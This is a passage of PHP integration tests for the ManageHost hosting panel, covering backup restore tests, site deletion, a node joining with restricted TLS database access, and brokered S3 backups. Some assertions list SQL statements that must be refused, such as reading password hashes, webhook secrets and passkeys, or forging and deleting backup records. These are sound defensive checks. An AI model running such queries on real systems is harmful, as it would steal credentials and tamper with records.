    exec('chown -R ' . escapeshellarg($site['system_user']) . ':www-data ' . escapeshellarg("{$home}/shared/storage"));
    $backupId = \ManageHost\Backup\BackupManager::fromConfig($db, new TestSystem())->backupSite((int) $site['id']);
    $backup = $db->first('SELECT * FROM backups WHERE id = ?', [$backupId]);

    // The live site moves on after the backup.
    file_put_contents("{$home}/public/page.html", 'changed live');
    $pdo->exec("INSERT INTO `{$live}`.orders VALUES (3, 1.00)");

    $tests = new \ManageHost\Backup\RestoreTests($db, Itest::$queue);
    $test = $tests->start($site, $backup, (int) Itest::$alice['id']);
    assert_same(['preparing', 'restore-test.alice-shop.test'], [$test['status'], $test['domain']]);
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $tests->start($site, $backup, (int) Itest::$alice['id']));
    $copy = (string) (json_decode((string) $test['copies'], true)[$live] ?? '');
    assert_true($copy !== '' && $copy !== $live, 'a database copy is planned');
    Itest::work();

    $test = $db->first('SELECT * FROM restore_tests WHERE id = ?', [$test['id']]);
    assert_same('ready', $test['status'], (string) $test['error'] . ' ' . (string) $db->scalar("SELECT log FROM jobs WHERE type = 'backup.restore_test' ORDER BY id DESC LIMIT 1"));
    $checks = \ManageHost\Backup\RestoreTests::checks($test);
    $byCheck = [];
    foreach ($checks as $c) {
        $byCheck[$c['check']][] = $c;
    }
    assert_true($byCheck['backup'][0]['ok'] && $byCheck['files'][0]['ok'], json_encode($checks));
    assert_true($byCheck['database'][0]['ok'] && str_contains($byCheck['database'][0]['detail'], '1 tables'), json_encode($checks));
    assert_true(str_contains($byCheck['config'][0]['detail'], '1 file(s)'), json_encode($checks));
    assert_true(isset($byCheck['home']), 'the home page was asked for');

    // The copy has the backup's files and data; the live site keeps its own.
    $testSite = $db->first('SELECT * FROM sites WHERE id = ?', [$test['test_site_id']]);
    assert_same(['restore_test', (int) $site['id'], 1], [$testSite['environment'], (int) $testSite['parent_site_id'], (int) ($testSite['basic_auth_hash'] !== null)]);
    $copyHome = "/srv/mh-test/sites/{$testSite['system_user']}";
    assert_same('original', file_get_contents("{$copyHome}/public/page.html"));
    assert_same('changed live', file_get_contents("{$home}/public/page.html"), 'live files untouched');
    assert_same("<?php return ['database' => '{$copy}', 'other' => '{$live}2'];", file_get_contents("{$copyHome}/public/config.php"), 'the copy names its own database');
    assert_true(str_contains((string) file_get_contents("{$home}/public/config.php"), "'{$live}'"), 'live config untouched');
    assert_same($testSite['system_user'], posix_getpwuid(fileowner("{$copyHome}/public/config.php"))['name']);
    assert_same('2', (string) $pdo->query("SELECT COUNT(*) FROM `{$copy}`.orders")->fetchColumn(), 'the copy has the backup\'s data');
    assert_same('3', (string) $pdo->query("SELECT COUNT(*) FROM `{$live}`.orders")->fetchColumn(), 'live data untouched');
    assert_same($copy, $db->scalar("SELECT value FROM site_env WHERE site_id = ? AND name = 'DB_DATABASE'", [$testSite['id']]));
    $sealed = [$db->scalar("SELECT sealed FROM site_env WHERE site_id = ? AND name = 'DB_PASSWORD'", [$site['id']]), $db->scalar("SELECT sealed FROM site_env WHERE site_id = ? AND name = 'DB_PASSWORD'", [$testSite['id']])];
    assert_true($sealed[1] !== null && $sealed[0] !== $sealed[1], 'the copy has its own database password');
    assert_true(!in_array($testSite['domain'], array_column((new \ManageHost\Billing\Billing($db))->sites((int) Itest::$alice['id']), 'domain'), true), 'not billed');

    // It works: recorded, and the copy and its database go.
    $tests->verdict($test, true, '', (int) Itest::$alice['id']);
    $tests->remove($test, (int) Itest::$alice['id']);
    Itest::work();
    $test = $db->first('SELECT * FROM restore_tests WHERE id = ?', [$test['id']]);
    assert_same(['removed', 'works', null], [$test['status'], $test['verdict'], $test['auth_password']]);
    assert_same(null, $db->first('SELECT id FROM sites WHERE id = ?', [$test['test_site_id'] ?? $testSite['id']]), 'copy removed');
    assert_same(0, (int) $db->scalar('SELECT COUNT(*) FROM `databases` WHERE name = ?', [$copy]), 'database copy removed');
    assert_same(0, (int) $pdo->query("SELECT COUNT(*) FROM information_schema.schemata WHERE schema_name = '{$copy}'")->fetchColumn());
    clearstatcache(true);
    assert_true(!is_dir($copyHome), 'copy files removed');
    assert_same([], glob('/srv/mh-test/backups/restore-test.alice-shop.test-*') ?: [], 'a removed copy is not archived');

    // Without settings the copy starts with no shared/ folder: the restore makes it. A problem is
    // reported to admins; an expired copy is removed on its own.
    $env->delete($site, (int) $db->scalar("SELECT id FROM site_env WHERE site_id = ? AND name = 'DB_DATABASE'", [$site['id']]), 2);
    $env->delete($site, (int) $db->scalar("SELECT id FROM site_env WHERE site_id = ? AND name = 'DB_PASSWORD'", [$site['id']]), 2);
    $test2 = $tests->start($site, $backup, (int) Itest::$alice['id']);
    Itest::work();
    $test2 = $db->first('SELECT * FROM restore_tests WHERE id = ?', [$test2['id']]);
    assert_same('ready', $test2['status'], (string) $test2['error']);
    $copy2 = $db->first('SELECT system_user FROM sites WHERE id = ?', [$test2['test_site_id']]);
    $copy2Home = "/srv/mh-test/sites/{$copy2['system_user']}";
    assert_same('kept', @file_get_contents("{$copy2Home}/shared/storage/note.txt"), 'shared files restored into a copy that had no shared/ folder');
    assert_true(is_file("{$copy2Home}/shared/storage/backups/.gitkeep"));
    assert_same($copy2['system_user'], posix_getpwuid(fileowner("{$copy2Home}/shared"))['name']);
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $tests->verdict($test2, false, '  ', (int) Itest::$alice['id']));
    $tests->verdict($test2, false, 'Images from last week are missing', (int) Itest::$alice['id']);
    $alerts = (new \ManageHost\Alerts\Alerts($db))->events(time());
    assert_true(in_array("restore_test.problem:{$test2['id']}", array_column($alerts, 'key'), true), 'admins alerted');
    $db->update('restore_tests', ['expires_at' => '2020-01-01 00:00:00'], 'id = ?', [$test2['id']]);
    assert_same(1, $tests->expire());
    Itest::work();
    assert_same('removed', $db->scalar('SELECT status FROM restore_tests WHERE id = ?', [$test2['id']]));
    assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM sites WHERE environment = 'restore_test'"));
    @unlink("{$home}/public/config.php");
    exec('rm -rf ' . escapeshellarg("{$home}/shared/storage"));
    $pdo->exec("DELETE FROM `{$live}`.orders WHERE id = 3");
});

test('integration: site.delete removes everything and archives files', function () {
    $site = Itest::$db->first("SELECT * FROM sites WHERE domain = 'alice-shop.test'");
    $zone = Itest::$db->first('SELECT * FROM zones WHERE id = ?', [$site['zone_id']]);
    Itest::sites()->delete($site, 1);
    $job = Itest::work();
    assert_same('done', $job['status'], $job['log']);
    assert_same(null, Itest::$db->first('SELECT id FROM sites WHERE id = ?', [$site['id']]));
    assert_same(false, posix_getpwnam($site['system_user']));
    assert_true(!is_file('/etc/nginx/managehost/sites/alice-shop.test.conf'), 'vhost removed');
    assert_true(!is_file('/srv/mh-test/ssl/alice-shop.test.key'), 'key removed');
    assert_same(true, Itest::$cf->certificates[$site['cf_cert_id']]['revoked']);
    $remaining = array_column(Itest::$cf->records[$zone['cf_zone_id']], 'name');
    assert_true(!in_array('alice-shop.test', $remaining, true) && !in_array('www.alice-shop.test', $remaining, true), 'site DNS records removed');
    $archives = glob('/srv/mh-test/backups/alice-shop.test-*.tar.gz.mhenc') ?: [];
    assert_same(1, count($archives), 'files archived, encrypted');
    assert_same([], glob('/srv/mh-test/backups/alice-shop.test-*.tar.gz') ?: [], 'no plain archive');
    assert_same('600', sprintf('%o', fileperms($archives[0]) & 0777), 'archive is root-only');
    $plainTar = '/srv/mh-test/deleted-check.tar.gz';
    $archiveKey = \ManageHost\Backup\Encryptor::keyIdOf($archives[0]);
    assert_same((string) Itest::$db->scalar('SELECT key_id FROM backup_keys WHERE user_id = ? AND retired_at IS NULL', [$site['user_id']]), $archiveKey, 'archived with the owner\'s backup key');
    (new \ManageHost\Backup\BackupKeys(Itest::$db))->encryptorById($archiveKey)->decryptFile($archives[0], $plainTar);
    exec('tar -tzf ' . escapeshellarg($plainTar) . ' 2>&1', $listing, $tarCode);
    assert_same(0, $tarCode, 'archive decrypts to a readable tar');
    assert_true(in_array($site['system_user'] . '/public/', $listing, true), 'archive holds the site home');
    unlink($plainTar);
    // A plain archive from an older version is encrypted in place; old ones expire.
    file_put_contents('/srv/mh-test/backups/old-site.test-20200101-000000.tar.gz', 'legacy');
    $pruned = \ManageHost\Provisioning\NodeProvisioner::pruneArchives();
    assert_true(in_array('encrypted old-site.test-20200101-000000.tar.gz', $pruned, true), implode('; ', $pruned));
    assert_true(!is_file('/srv/mh-test/backups/old-site.test-20200101-000000.tar.gz'), 'legacy plain archive gone');
    touch('/srv/mh-test/backups/old-site.test-20200101-000000.tar.gz.mhenc', time() - 31 * 86400);
    $pruned = \ManageHost\Provisioning\NodeProvisioner::pruneArchives();
    assert_true(in_array('removed old-site.test-20200101-000000.tar.gz.mhenc (older than 30 days)', $pruned, true), implode('; ', $pruned));
    assert_same(1, count(glob('/srv/mh-test/backups/*.mhenc') ?: []), 'recent archive kept');
    exec('nginx -t 2>&1', $out, $code);
    assert_same(0, $code, implode("\n", $out));

    // blog.alice-shop.test still uses the zone: it stays, rules and all.
    $cfZone = (string) $zone['cf_zone_id'];
    assert_true(Itest::$db->scalar('SELECT 1 FROM zones WHERE id = ?', [$zone['id']]) !== null, 'zone kept while another site uses it');
    // The last site goes: ManageHost's rules come out, the customer's own rule and records stay, and the
    // zone leaves the panel but not the Cloudflare account. A record whose ID was lost is swept up too.
    Itest::$cf->rulesets[$cfZone]['http_request_firewall_custom'][] = ['id' => 'c9', 'ref' => 'customer-own', 'expression' => 'true', 'action' => 'log'];
    Itest::$cf->records[$cfZone]['mx1'] = ['id' => 'mx1', 'type' => 'MX', 'name' => 'alice-shop.test', 'content' => 'mail.example.net', 'proxiable' => false];
    Itest::$cf->records[$cfZone]['lost'] = ['id' => 'lost', 'type' => 'A', 'name' => 'blog.alice-shop.test', 'content' => '192.0.2.99', 'proxied' => true, 'proxiable' => true, 'comment' => 'Managed by ManageHost'];
    $blog = Itest::$db->first("SELECT * FROM sites WHERE domain = 'blog.alice-shop.test'");
    Itest::sites()->delete($blog, 1);
    Itest::work();
    assert_same(null, Itest::$db->scalar('SELECT id FROM zones WHERE id = ?', [$zone['id']]), 'zone no longer in the panel');
    assert_true(isset(Itest::$cf->zones[$cfZone]), 'zone still in the Cloudflare account');
    assert_same(['customer-own'], array_column(Itest::$cf->rulesets[$cfZone]['http_request_firewall_custom'], 'ref'), 'only the customer\'s own rule is left');
    assert_same([], array_values(array_filter(Itest::$cf->rulesets[$cfZone]['http_ratelimit'] ?? [], fn ($r) => str_starts_with((string) ($r['ref'] ?? ''), 'managehost_'))));
    assert_true(isset(Itest::$cf->records[$cfZone]['mx1']), 'records ManageHost didn\'t make stay');
    assert_true(!isset(Itest::$cf->records[$cfZone]['lost']), 'a ManageHost record whose ID was lost is removed too');
});

test('integration: a second node joins with least-privilege TLS database access and serves an HA site', function () {
    $db = Itest::$db;
    Itest::$root->exec('DROP DATABASE IF EXISTS managehost_itest_node_2');
    Itest::$root->exec("DROP USER IF EXISTS 'mh_node_2'@'127.0.0.1'");
    $manager = new \ManageHost\Nodes\NodeManager($db, Itest::$root);
    $added = $manager->add(['name' => 'web2', 'ipv4' => '192.0.2.20', 'ipv6' => '2001:db8::20', 'private_ip' => '127.0.0.1', 'db_host' => '127.0.0.1']);
    assert_same(2, $added['server_id']);
    $joined = \ManageHost\Nodes\NodeManager::configFromBundle($added['bundle'], '/srv/mh-test/keys/control-ca.pem', '/srv/mh-test/keys/node2.key');
    $nodeConfig = eval('?>' . $joined['config']);
    assert_same(['server_id' => 2, 'role' => 'node', 'name' => 'web2', 'kind' => 'web'], $nodeConfig['node']);
    assert_true(!isset($nodeConfig['cloudflare']), 'nodes never receive Cloudflare credentials');
    assert_true(!isset($nodeConfig['backups']['encryption_key']), 'nodes never receive the platform backup key');
    assert_true(str_contains($joined['ca'], 'BEGIN CERTIFICATE'), 'bundle carries the control database CA');
    file_put_contents('/srv/mh-test/keys/control-ca.pem', $joined['ca']);

    // The node prints its key; an administrator approves it on the control server.
    $nodeKey = \ManageHost\Nodes\Sealer::ensureKeyFile('/srv/mh-test/keys/node2.key');
    assert_throws(InvalidArgumentException::class, fn () => $manager->approve(2, 'not-a-key'));
    $manager->approve(2, $nodeKey);
    assert_same('active', $db->scalar('SELECT status FROM servers WHERE id = 2'));

    // The node's own connection: TLS required, views only.
    $c = $nodeConfig['db'];
    assert_throws(PDOException::class, fn () => \ManageHost\Core\Database::connect('127.0.0.1', 3306, $c['name'], $c['user'], $c['password']), 'plain-text connection refused');
    $nodeDb = \ManageHost\Core\Database::connect('127.0.0.1', 3306, $c['name'], $c['user'], $c['password'], null, ['ssl_ca' => $c['ssl_ca']]);
    assert_true((string) $nodeDb->first("SHOW SESSION STATUS LIKE 'Ssl_cipher'")['Value'] !== '', 'connection is encrypted');
    foreach (['SELECT * FROM managehost_itest.users', 'SELECT * FROM managehost_itest.jobs', 'SELECT webhook_secret FROM sites', 'SELECT * FROM passkeys', 'SELECT email FROM users', 'SELECT password_hash FROM users', 'SELECT name FROM users'] as $sql) {
        assert_throws(PDOException::class, fn () => $nodeDb->all($sql), "denied: {$sql}");
    }
    assert_throws(PDOException::class, fn () => $nodeDb->query("INSERT INTO jobs (type, payload, status, created_at) VALUES ('site.delete', '{}', 'queued', NOW())"), 'nodes cannot queue work');
    assert_throws(PDOException::class, fn () => $nodeDb->query("UPDATE servers SET public_key = 'x' WHERE id = 2"), 'nodes cannot swap their key');

    // An HA site on both servers.
    $id = Itest::sites()->create(Itest::$bob, 'bob-ha.test', Itest::$php, true, (int) Itest::$admin['id'], 'api', [1, 2]);
    assert_same([1, 2], (new \ManageHost\Services\Placements($db))->serverIds($id));
    Itest::work(); // control: zone, DNS, certificate, then installs on server 1
    $zone = $db->first("SELECT * FROM zones WHERE name = 'bob-ha.test'");
    $a = array_values(array_filter(Itest::$cf->records[$zone['cf_zone_id']], fn ($r) => $r['name'] === 'bob-ha.test' && $r['type'] === 'A'));
    $contents = array_column($a, 'content');
    sort($contents);
    assert_same(['192.0.2.10', '192.0.2.20'], $contents, 'one proxied record per node');
    assert_same([true, true], array_column($a, 'proxied'));
    assert_same('pending', $db->scalar('SELECT status FROM sites WHERE id = ?', [$id]), 'not live until every node has installed');
    assert_same(1, (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE status = 'queued' AND server_id = 2"));

    // Node 2's agent runs the real install through its restricted views.
    $control = \ManageHost\Core\Config::all();
    \ManageHost\Core\Config::set(\ManageHost\Core\Config::merge($control, ['node' => ['server_id' => 2, 'role' => 'node'], 'paths' => ['node_key' => '/srv/mh-test/keys/node2.key']]));
    try {
        $agent = new \ManageHost\Provisioning\Worker($nodeDb, new \ManageHost\Services\JobQueue($nodeDb), new TestSystem(), null, Itest::$root, 2, false);
        $agent->heartbeat(true);
        $job = $agent->claim();
        assert_same('site.install', $job['type']);
        assert_same(null, $agent->claim(), 'a node only sees its own jobs');
        ob_start();
        $agent->process($job);
        ob_end_clean();
        $row = $db->first('SELECT * FROM jobs WHERE id = ?', [$job['id']]);
        assert_same('done', $row['status'], (string) $row['log']);
        assert_true(!str_contains((string) $row['payload'], 'BEGIN'), 'sealed certificate scrubbed from the payload');
        assert_true(str_contains((string) $row['log'], '] '), 'the node\'s output lines are folded into jobs.log');
        assert_same(0, (int) $db->scalar('SELECT COUNT(*) FROM job_log_lines WHERE job_id = ?', [$job['id']]), 'and none are left waiting');
        $other = (int) $db->scalar('SELECT id FROM jobs WHERE server_id IS NULL OR server_id <> 2 ORDER BY id DESC LIMIT 1');
        assert_throws(PDOException::class, fn () => $nodeDb->insert('job_log_lines', ['job_id' => $other, 'line' => 'forged']), 'a node writes output for its own jobs only');
    } finally {
        \ManageHost\Core\Config::set($control);
    }
    assert_true($db->scalar('SELECT last_seen_at FROM servers WHERE id = 2') !== null, 'heartbeat recorded through the view');
    assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM site_placements WHERE site_id = ? AND status <> 'active'", [$id]));
    Itest::work(); // control releases the barrier
    assert_same('active', $db->scalar('SELECT status FROM sites WHERE id = ?', [$id]));

    // Cloudflare Load Balancing takes over the hostname when enabled.
    \ManageHost\Core\Config::set(\ManageHost\Core\Config::merge($control, ['cloudflare' => ['load_balancing' => true]]));
    try {
        Itest::$queue->dispatch('site.dns_sync', ['site_id' => $id], null, $id);
        $job = Itest::work();
        assert_same('done', $job['status'], $job['log']);
        $pool = array_values(Itest::$cf->lb['pools'])[0];
        assert_same(['192.0.2.10', '192.0.2.20'], array_column($pool['origins'], 'address'));
        assert_same('bob-ha.test', array_values(Itest::$cf->lb['monitors'])[0]['header']['Host'][0]);
        assert_same(true, array_values(Itest::$cf->lb['lbs'])[0]['proxied']);
        $left = array_filter(Itest::$cf->records[$zone['cf_zone_id']], fn ($r) => $r['name'] === 'bob-ha.test');
        assert_same([], array_values($left), 'plain A/AAAA records removed under the load balancer');

        // Draining a node disables its origin; the pool keeps serving from the other.
        $db->update('site_placements', ['in_rotation' => 0], 'site_id = ? AND server_id = 2', [$id]);
        Itest::$queue->dispatch('site.dns_sync', ['site_id' => $id], null, $id);
        Itest::work();
        $pool = array_values(Itest::$cf->lb['pools'])[0];
        assert_same([true], array_column($pool['origins'], 'enabled'));
        $db->update('site_placements', ['in_rotation' => 1], 'site_id = ? AND server_id = 2', [$id]);

        // Without the add-on, fall back to records per node.
        Itest::$cf->lbEntitled = false;
        $db->update('sites', ['lb_id' => null, 'lb_pool_id' => null, 'lb_monitor_id' => null], 'id = ?', [$id]);
        Itest::$queue->dispatch('site.dns_sync', ['site_id' => $id], null, $id);
        $job = Itest::work();
        assert_true(str_contains($job['log'], 'falling back'), $job['log']);
        $a = array_filter(Itest::$cf->records[$zone['cf_zone_id']], fn ($r) => $r['name'] === 'bob-ha.test' && $r['type'] === 'A');
        assert_same(2, count($a));
        Itest::$cf->lbEntitled = true;
    } finally {
        \ManageHost\Core\Config::set($control);
    }

    // Backup keys: node 2 holds Bob's (his site is there), never Alice's (hers aren't).
    $keys = new \ManageHost\Backup\BackupKeys($db);
    $keys->sync();
    $bobKey = $keys->ensure((int) Itest::$bob['id']);
    $aliceKey = $keys->ensure((int) Itest::$alice['id']);
    $keys->sync();
    $on2 = $db->all('SELECT key_id, user_id, active FROM node_backup_keys WHERE server_id = 2');
    assert_same([[$bobKey['key_id'], (int) Itest::$bob['id'], 1]], array_map(fn ($r) => [$r['key_id'], (int) $r['user_id'], (int) $r['active']], $on2));
    $aliceOn1 = (bool) $db->scalar('SELECT 1 FROM site_placements p JOIN sites s ON s.id = p.site_id WHERE p.server_id = 1 AND s.user_id = ?', [Itest::$alice['id']]);
    assert_same($aliceOn1, (bool) $db->scalar('SELECT 1 FROM node_backup_keys WHERE server_id = 1 AND key_id = ?', [$aliceKey['key_id']]), 'the control server holds Alice\'s key exactly when it holds her sites');
    $plainFile = '/srv/mh-test/key-check.txt';
    file_put_contents($plainFile, 'bob backup');
    \ManageHost\Core\Config::set(\ManageHost\Core\Config::merge($control, ['node' => ['server_id' => 2, 'role' => 'node'], 'paths' => ['node_key' => '/srv/mh-test/keys/node2.key', 'vault_key' => '/nonexistent/vault.key']]));
    try {
        $nodeKeys = new \ManageHost\Backup\BackupKeys($nodeDb);
        $enc = $nodeKeys->encryptorFor((int) Itest::$bob['id']);
        assert_same($bobKey['key_id'], $enc->keyId);
        $enc->encryptFile($plainFile, "{$plainFile}.mhenc");
        assert_throws(\ManageHost\Backup\KeyNotReady::class, fn () => $nodeKeys->encryptorFor((int) Itest::$alice['id']));
        assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => $nodeKeys->encryptorById($aliceKey['key_id']));
        assert_throws(PDOException::class, fn () => $nodeDb->all('SELECT * FROM managehost_itest.backup_keys'), 'nodes never see the vault copies');
        assert_same(1, count($nodeDb->all('SELECT * FROM node_backup_keys')), 'a node sees only its own key copies');
    } finally {
        \ManageHost\Core\Config::set($control);
    }
    // The control server opens it with the vault (downloads); a rotated key still opens older backups.
    $keys->encryptorById($bobKey['key_id'])->decryptFile("{$plainFile}.mhenc", "{$plainFile}.out");
    assert_same('bob backup', file_get_contents("{$plainFile}.out"));
    $newKey = $keys->rotate((int) Itest::$bob['id']);
    $keys->sync();
    assert_same([[$bobKey['key_id'], 0], [$newKey['key_id'], 1]], array_map(fn ($r) => [$r['key_id'], (int) $r['active']], $db->all('SELECT key_id, active FROM node_backup_keys WHERE server_id = 2 ORDER BY active')));
    \ManageHost\Core\Config::set(\ManageHost\Core\Config::merge($control, ['node' => ['server_id' => 2, 'role' => 'node'], 'paths' => ['node_key' => '/srv/mh-test/keys/node2.key', 'vault_key' => '/nonexistent/vault.key']]));
    try {
        $nodeKeys = new \ManageHost\Backup\BackupKeys($nodeDb);
        assert_same($newKey['key_id'], $nodeKeys->encryptorFor((int) Itest::$bob['id'])->keyId, 'new backups use the new key');
        $nodeKeys->encryptorById($bobKey['key_id'])->decryptFile("{$plainFile}.mhenc", "{$plainFile}.out2");
        assert_same('bob backup', file_get_contents("{$plainFile}.out2"));
    } finally {
        \ManageHost\Core\Config::set($control);
    }
    // A copy a server shouldn't have (or one sealed to a key it no longer has) is withdrawn or replaced.
    $db->insert('node_backup_keys', ['server_id' => 2, 'key_id' => $aliceKey['key_id'], 'user_id' => Itest::$alice['id'], 'active' => 1, 'sealed' => 'x', 'server_key' => 'x', 'updated_at' => gmdate('Y-m-d H:i:s')]);
    $db->update('node_backup_keys', ['server_key' => 'stale'], 'server_id = 2 AND key_id = ?', [$newKey['key_id']]);
    $r = $keys->sync();
    assert_same([1, 1], [$r['added'], $r['removed']]);
    assert_same(0, (int) $db->scalar('SELECT COUNT(*) FROM node_backup_keys WHERE server_id = 2 AND key_id = ?', [$aliceKey['key_id']]));
    array_map('unlink', glob("{$plainFile}*") ?: []);

    // A node can't be retired while it serves sites.
    assert_throws(RuntimeException::class, fn () => $manager->retire(2));
});

test('integration: a server without storage credentials backs up and restores through the control server, and can delete nothing', function () {
    if (!getenv('MH_TEST_S3')) {
        echo "    (skipped: set MH_TEST_S3 to an S3 endpoint, e.g. moto_server)\n";
        return;
    }
    $db = Itest::$db;
    [$nodeDb] = itest_agent();
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-ha.test'");
    (new \ManageHost\Backup\BackupKeys($db))->sync();
    $s3 = \ManageHost\Backup\S3Client::fromConfig(\ManageHost\Core\Config::get('backups.s3'));
    $part = 5 * 1024 * 1024;
    $broker = new \ManageHost\Backup\BackupBroker($db, $s3, $part);
    $home = "/srv/mh-test/sites/{$site['system_user']}";
    $public = \ManageHost\Backup\BackupManager::publicParent($home) . '/public';
    file_put_contents("{$public}/big.bin", random_bytes(11 * 1024 * 1024)); // three parts
    file_put_contents("{$public}/page.html", 'before');
    $grantsBefore = (int) $db->scalar('SELECT COALESCE(MAX(id), 0) FROM backup_grants');
    $auditBefore = (int) $db->scalar('SELECT COALESCE(MAX(id), 0) FROM audit_log');
    $nodeManager = fn () => new \ManageHost\Backup\BackupManager($nodeDb, new TestSystem(), new \ManageHost\Backup\BrokeredStore($nodeDb, fn () => $broker->runOnce(), 10), null);
    try {
        // Server 2 backs up through the broker: a multipart upload over presigned links.
        $id = itest_as_node2(fn () => $nodeManager()->backupSite((int) $site['id'], 'manual'));
        $grant = $db->first("SELECT * FROM backup_grants WHERE backup_id = ? AND op = 'put'", [$id]);
        assert_same(['done', 2], [$grant['status'], (int) $grant['server_id']]);
        assert_true($grant['upload_id'] !== null && count(json_decode($grant['urls'], true)['parts']) === 3, 'sent in parts');
        $row = $db->first('SELECT * FROM backups WHERE id = ?', [$id]);
        assert_true($row['verified_at'] === null, 'not trusted until the control server has looked');
        $broker->runOnce();
        $row = $db->first('SELECT * FROM backups WHERE id = ?', [$id]);
        assert_true($row['verified_at'] !== null && $row['status'] === 'done', 'verified in storage');
        assert_same($grant['object_key'], $row['storage_key']);
        assert_true(str_starts_with($row['storage_key'], 'itest/panel.platform.test/sites/bob-ha.test/'), $row['storage_key']);
        assert_same((int) $row['size_bytes'], $s3->head($row['storage_key']));

        // Nothing it holds can rename, delete or vouch for a backup.
        foreach ([
            "UPDATE backups SET storage_key = 'itest/other' WHERE id = {$id}",
            "UPDATE backups SET verified_at = NOW() WHERE id = {$id}",
            "DELETE FROM backups WHERE id = {$id}",
            "INSERT INTO backups (server_id, kind, label, status, storage_key, started_at) VALUES (2, 'server', 'server', 'done', 'itest/x', NOW())",
            "UPDATE backup_grants SET object_key = 'itest/x', answered_at = NOW() WHERE backup_id = {$id}",
            "INSERT INTO backup_grants (server_id, op, backup_id) VALUES (1, 'get', {$id})",
        ] as $sql) {
            assert_throws(PDOException::class, fn () => $nodeDb->query($sql), $sql);
        }
        assert_same(0, itest_as_node2(fn () => $nodeManager()->prune(14)), 'servers never prune');

        // Refused: a second upload over a stored backup, and reading another server's backup.
        $alice = (int) $db->scalar("SELECT id FROM backups WHERE kind = 'server' AND server_id = 1 AND verified_at IS NOT NULL ORDER BY id DESC LIMIT 1");
        assert_true($alice > 0, 'a backup of server 1 exists');
        $ask = function (string $op, int $backupId) use ($nodeDb, $broker): array {
            $g = $nodeDb->insert('backup_grants', ['server_id' => 2, 'op' => $op, 'backup_id' => $backupId, 'size_bytes' => 10]);
            $broker->runOnce();
            return $nodeDb->first('SELECT * FROM backup_grants WHERE id = ?', [$g]);
        };
        assert_same('refused', $ask('put', $id)['status']);
        assert_same('refused', $ask('get', $alice)['status']);
        assert_same(2, (int) $db->scalar("SELECT COUNT(*) FROM audit_log WHERE action = 'backup.grant_refused' AND id > ?", [$auditBefore]));
        $by = [];
        foreach ((new \ManageHost\Security\Checkup($db))->run()['sections'] as $section) {
            foreach ($section['checks'] as $c) {
                $by[$c['key']] = $c;
            }
        }
        assert_same('fail', $by['backup_refusals']['status']);
        $get = $ask('get', $id);
        assert_same('ready', $get['status']);
        assert_true(str_contains(json_decode($get['urls'], true)['get'], 'X-Amz-Signature='), 'a read link');

        // Restore on server 2, through a read link.
        file_put_contents("{$public}/page.html", 'defaced');
        itest_as_node2(fn () => $nodeManager()->restoreSite($id));
        assert_same('before', file_get_contents("{$public}/page.html"));

        // A server reporting a good backup failed can't get it pruned: retention trusts the control server's check.
        $db->query('UPDATE backups SET started_at = UTC_TIMESTAMP() - INTERVAL 40 DAY WHERE id = ?', [$id]);
        $nodeDb->update('backups', ['status' => 'failed'], 'id = ?', [$id]);
        \ManageHost\Backup\BackupManager::fromConfig($db, new TestSystem())->prune(14);
        assert_true((bool) $db->scalar('SELECT 1 FROM backups WHERE id = ?', [$id]), 'still kept: the newest verified backup of the site');
        assert_true($s3->head($row['storage_key']) !== null, 'object still stored');

        // mh backup test from a server: upload and read back through the broker.
        $msg = itest_as_node2(fn () => (new \ManageHost\Backup\BrokeredStore($nodeDb, fn () => $broker->runOnce(), 10))->test());
        assert_true(str_contains($msg, 'through the control server'), $msg);

        // An abandoned multipart upload is aborted by housekeeping.
        $big = $nodeDb->insert('backups', ['site_id' => $site['id'], 'scope' => 'full', 'server_id' => 2, 'kind' => 'site', 'label' => 'bob-ha.test', 'status' => 'running', 'trigger_type' => 'manual', 'encrypted' => 0, 'started_at' => gmdate('Y-m-d H:i:s')]);
        $g = $nodeDb->insert('backup_grants', ['server_id' => 2, 'op' => 'put', 'backup_id' => $big, 'size_bytes' => 11 * 1024 * 1024]);
        $broker->runOnce();
        $g = $db->first('SELECT * FROM backup_grants WHERE id = ?', [$g]);
        assert_true($g['status'] === 'ready' && $g['upload_id'] !== null, 'a multipart upload was started');
        $db->query('UPDATE backup_grants SET answered_at = UTC_TIMESTAMP() - INTERVAL 1 DAY WHERE id = ?', [$g['id']]);
        $broker->housekeeping();
        $g = $db->first('SELECT * FROM backup_grants WHERE id = ?', [$g['id']]);
        assert_same(['failed', null], [$g['status'], $g['upload_id']], 'abandoned upload aborted');
    } finally {
        @unlink("{$public}/big.bin");
        foreach ($db->all("SELECT storage_key FROM backups WHERE site_id = ? AND storage_key IS NOT NULL", [$site['id']]) as $b) {
            try {
                $s3->delete($b['storage_key']);
            } catch (\Throwable) {
            }
        }
        $db->query('DELETE FROM backups WHERE site_id = ?', [$site['id']]);
        $db->query('DELETE FROM backup_grants WHERE id > ?', [$grantsBefore]);
        $db->query("DELETE FROM audit_log WHERE action = 'backup.grant_refused' AND id > ?", [$auditBefore]);
    }
});

/** A throwaway git repository the deploy tests push commits to. */
function itest_repo_commit(string $message, array $files, array $delete = []): string
{
    $work = '/srv/mh-test/repo-work';
    if (!is_dir('/srv/mh-test/repo.git')) {
        exec('git init -q --bare -b main /srv/mh-test/repo.git && git init -q -b main ' . $work);
        exec("git -C {$work} config user.email dev@example.test && git -C {$work} config user.name Dev");
        exec("git -C {$work} remote add origin /srv/mh-test/repo.git");
    }
    foreach ($files as $path => $content) {
        @mkdir(dirname("{$work}/{$path}"), 0755, true);
        file_put_contents("{$work}/{$path}", $content);
    }
    foreach ($delete as $path) {
        @unlink("{$work}/{$path}");
    }
    exec("git -C {$work} add -A && git -C {$work} commit -q -m " . escapeshellarg($message) . " && git -C {$work} push -q origin main 2>&1", $out, $code);
    assert_same(0, $code, implode("\n", $out));
    return trim((string) shell_exec("git -C {$work} rev-parse HEAD"));
}

test('integration: the control database serves a platform-CA certificate and nodes switch to verifying it', function () {
    $root = Itest::$root;
    $saved = \ManageHost\Core\Config::all();
    $before = $root->query('SELECT @@ssl_ca, @@ssl_cert, @@ssl_key')->fetch(PDO::FETCH_NUM);
    $base = '/srv/mh-test/db-tls-' . bin2hex(random_bytes(3));
    mkdir($base, 0755);
